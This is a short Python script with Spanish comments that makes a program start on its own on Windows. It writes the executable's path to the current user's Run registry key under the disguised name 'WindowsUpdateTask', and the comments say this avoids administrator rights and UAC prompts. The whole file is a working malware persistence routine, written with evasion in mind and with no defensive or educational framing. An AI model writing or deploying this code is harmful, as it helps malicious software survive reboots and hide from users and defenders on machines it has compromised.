import winreg
import os
import sys

def establecer_persistencia():
    # 1. Obtenemos la ruta real de nuestro archivo ejecutable o script
    # Si es un .exe creado con PyInstaller, sys.executable nos da la ruta del .exe
    ruta_software = os.path.realpath(sys.executable)
    
    # 2. Definimos la ubicación en el Registro de Windows (Solo para el usuario actual)
    # No requiere permisos de Administrador, lo que lo hace muy efectivo
    clave_reg = r"Software\Microsoft\Windows\CurrentVersion\Run"
    
    try:
        # Abrimos la clave del registro con permisos de escritura
        # HKEY_CURRENT_USER es ideal porque no salta el aviso de UAC (Escudo de Windows)
        hkey = winreg.OpenKey(winreg.HKEY_CURRENT_USER, clave_reg, 0, winreg.KEY_SET_VALUE)
        
        # Creamos una nueva entrada llamada "WindowsUpdateTask" (Nombre falso para camuflar)
        winreg.SetValueEx(hkey, "WindowsUpdateTask", 0, winreg.REG_SZ, ruta_software)
        
        winreg.CloseKey(hkey)
        return True
    except Exception as e:
        print(f"Error al crear persistencia: {e}")
        return False

if __name__ == "__main__":
    if establecer_persistencia():
        print("Persistencia activada con éxito.")
